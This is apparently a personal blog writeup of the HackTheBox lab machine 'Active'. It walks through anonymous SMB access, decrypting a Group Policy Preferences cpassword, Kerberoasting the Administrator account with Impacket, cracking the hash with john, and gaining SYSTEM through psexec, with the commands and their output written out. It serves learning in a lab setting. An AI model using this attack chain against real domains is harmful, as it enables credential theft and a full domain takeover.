---
title: "Hackthebox Active Walkthrough"
description: "Hackthebox Active Walkthrough"
date: 2026-12-22 19:59:48 +0530
categories: [Walkthrough]
tags: [hackthebox,Active,Walkthrough,Windows,ActiveDirectory]
image :
    path : /assets/img/active/banner.png
---

- Active is a Windows Easy Level Active Directory Machine . we grab a `Groups.xml` file from an anonymous SMB share , decrypt the `GPP cpassword` to get a service account , and then `Kerberoast` the Administrator account to fully own the domain .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- First we start with the nmap scan

```
â”Œâ”€â”€(kaliã‰¿kali)-[~]
â””â”€$ nmap -p$ports -sC -sV 10.10.10.100
PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Microsoft DNS 6.1.7601
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: active.htb)
445/tcp   open  microsoft-ds?
...
Service Info: Host: DC; OS: Windows
```

![](/assets/img/active/20250628171705.png)

![](/assets/img/active/20250628171659.png)

- this is clearly a Domain Controller for `active.htb` , all the usual AD ports are open (Kerberos , LDAP , SMB , DNS) . with no creds yet the first thing to try on AD is anonymous SMB access .

## <span style="color: DarkSalmon;"><b># Foothold â€” GPP cpassword</b></span>
-----

- i list the SMB shares and the `Replication` share allows anonymous login . this is the SYSVOL replica , so it contains group policy files .

```
â”Œâ”€â”€(kaliã‰¿kali)-[~]
â””â”€$ smbclient //10.10.10.100/Replication
Anonymous login successful
smb: \> cd active.htb
```

![](/assets/img/active/20250629063040.png)

- digging through the policies i find a `Groups.xml` file , and inside it there is a username and a `cpassword` attribute .

![](/assets/img/active/20250629065357.png)

![](/assets/img/active/20250629065408.png)

```
name="active.htb\SVC_TGS"
cpassword="edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ"
```

- this is the classic `GPP` (Group Policy Preferences) password leak . Microsoft used to store these passwords AES encrypted in SYSVOL , but they published the AES key , so anyone can decrypt a `cpassword` . kali has `gpp-decrypt` for exactly this .

```
â””â”€$ gpp-decrypt edBSHOwhZLTjt/QS9FeIcJ83mjWA98gw9guKOhJOdcqh+ZGMeXOsQbCpZ3xUjTLfCuNH8pG5aSVYdYw/NglVmQ
GPPstillStandingStrong2k18
```

- so we now have valid domain credentials `SVC_TGS:GPPstillStandingStrong2k18` . i use them to read the user flag off SVC_TGS's desktop over SMB .

![](/assets/img/active/20250629065859.png)

![](/assets/img/active/20250629070242.png)

```
smb: \SVC_TGS\Desktop\> get user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation â€” Kerberoasting</b></span>
-----

- now that i have a valid domain account i go for `Kerberoasting` . the idea is to request a service ticket for an account that has an SPN set , because the ticket is encrypted with that account's password hash , which we can then crack offline . i use Impacket's `GetUserSPNs.py` .

```
â””â”€$ GetUserSPNs.py -request -dc-ip 10.10.10.100 active.htb/SVC_TGS -save -outputfile GetUserSPNs.out
ServicePrincipalName  Name           MemberOf
--------------------  -------------  ----------------------------------------
active/CIFS:445       Administrator  CN=Group Policy Creator Owners,...
```

- the account with an SPN is `Administrator` itself , which is perfect . i get its TGS hash and crack it with john

```
â””â”€$ john GetUserSPNs.out --wordlist=/usr/share/wordlists/rockyou.txt 
Ticketmaster1968 (?)
```

- and we crack the Administrator password `Ticketmaster1968` . now i just psexec in as the domain admin

```
â””â”€$ psexec.py active.htb/administrator@10.10.10.100
C:\Windows\system32>whoami  
nt authority\system
C:\Users\Administrator\Desktop> type root.txt
4ed2003e8f4125fa6c3576983383f50e
```

- and we are `nt authority\system` on the Domain Controller , owning the whole domain . Active is one of the best beginner AD boxes , it teaches GPP cpassword leaks and Kerberoasting which are both super relevant in real engagements .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, Iâ€™d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
